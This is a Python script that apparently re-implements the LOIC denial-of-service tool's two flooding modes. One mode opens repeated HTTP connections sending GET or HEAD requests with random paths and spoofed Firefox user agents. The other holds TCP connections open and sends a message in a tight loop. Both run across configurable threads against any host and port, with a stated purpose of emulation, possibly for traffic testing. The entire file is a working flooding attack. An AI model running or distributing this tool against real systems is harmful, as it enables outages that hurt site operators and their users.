"""Source-faithful emulator of LOIC's two flooders (NewEraCracker/LOIC master, src/HTTPFlooder.cs, src/XXPFlooder.cs,
src/Functions.cs; defaults from src/frmMain.Designer.cs: 10 threads, message "U dun goofed", subsite "/", speed slider 0).
LOIC is a WinForms .NET program that does not run headless, so each thread here repeats the C# send loop:

  http: per iteration a NEW TCP connection (NoDelay), one request built like Functions.RandomHttpHeader:
        "GET <subsite>[6 random A-Z] HTTP/1.1\r\nHost: <host>\r\nUser-Agent: <random Firefox 36-46 UA>\r\nAccept: */*\r\n\r\n",
        then close (no wait for the reply: "Wait for reply" unchecked); then Thread.Sleep(Delay + 1) ms.
  tcp:  ONE TCP connection per thread (NoDelay), then in a loop send <message>[+6 random A-Z] and Thread.Sleep(Delay + 1) ms;
        on a send error (the server closed) count a failure and open a new connection, as the C# outer loop does.

Usage: loic_emu.py <host> <http|tcp> <seconds> [--threads 10] [--delay 0] [--port 80] [--message "U dun goofed"]
        [--random-url] [--random-msg] [--head]
Standard library only.
"""
import argparse, random, socket, string, threading, time
ap = argparse.ArgumentParser()
ap.add_argument("host"); ap.add_argument("mode", choices=["http", "tcp"]); ap.add_argument("seconds", type=float)
ap.add_argument("--threads", type=int, default=10); ap.add_argument("--delay", type=int, default=0)
ap.add_argument("--port", type=int, default=80); ap.add_argument("--message", default="U dun goofed")
ap.add_argument("--random-url", action="store_true"); ap.add_argument("--random-msg", action="store_true")
ap.add_argument("--head", action="store_true")
a = ap.parse_args()
NTV = ["6.0", "6.1", "6.2", "6.3", "10.0"]
def rstr(n=6): return "".join(random.choice(string.ascii_uppercase) for _ in range(n))
def ua():
    v = random.randint(36, 46)
    if random.random() >= 0.5:
        return "Mozilla/5.0 (Windows NT %s; WOW64; rv:%d.0) Gecko/20100101 Firefox/%d.0" % (random.choice(NTV), v, v)
    return "Mozilla/5.0 (Windows NT %s; rv:%d.0) Gecko/20100101 Firefox/%d.0" % (random.choice(NTV), v, v)
stop = time.time() + a.seconds
stats = {"sent": 0, "failed": 0, "conns": 0}
lock = threading.Lock()
def http_worker():
    while time.time() < stop:
        try:
            s = socket.create_connection((a.host, a.port), timeout=5); s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except OSError:
            with lock: stats["failed"] += 1
            time.sleep((a.delay + 1) / 1000); continue
        req = "%s %s%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\n\r\n" % (
            "HEAD" if a.head else "GET", "/", rstr() if a.random_url else "", a.host, ua())
        try:
            s.sendall(req.encode())
            with lock: stats["sent"] += 1; stats["conns"] += 1
        except OSError:
            with lock: stats["failed"] += 1
        s.close()
        time.sleep((a.delay + 1) / 1000)
def tcp_worker():
    while time.time() < stop:
        try:
            s = socket.create_connection((a.host, a.port), timeout=5); s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            with lock: stats["conns"] += 1
        except OSError:
            continue
        try:
            while time.time() < stop:
                s.send((a.message + (rstr() if a.random_msg else "")).encode())
                with lock: stats["sent"] += 1
                time.sleep((a.delay + 1) / 1000)
        except OSError:
            with lock: stats["failed"] += 1
        s.close()
ts = [threading.Thread(target=http_worker if a.mode == "http" else tcp_worker) for _ in range(a.threads)]
[t.start() for t in ts]; [t.join() for t in ts]
print("loic_emu %s: %d threads, delay %d, %.1f s: sent %d, connections %d, failed %d" % (a.mode, a.threads, a.delay, a.seconds, stats["sent"], stats["conns"], stats["failed"]))
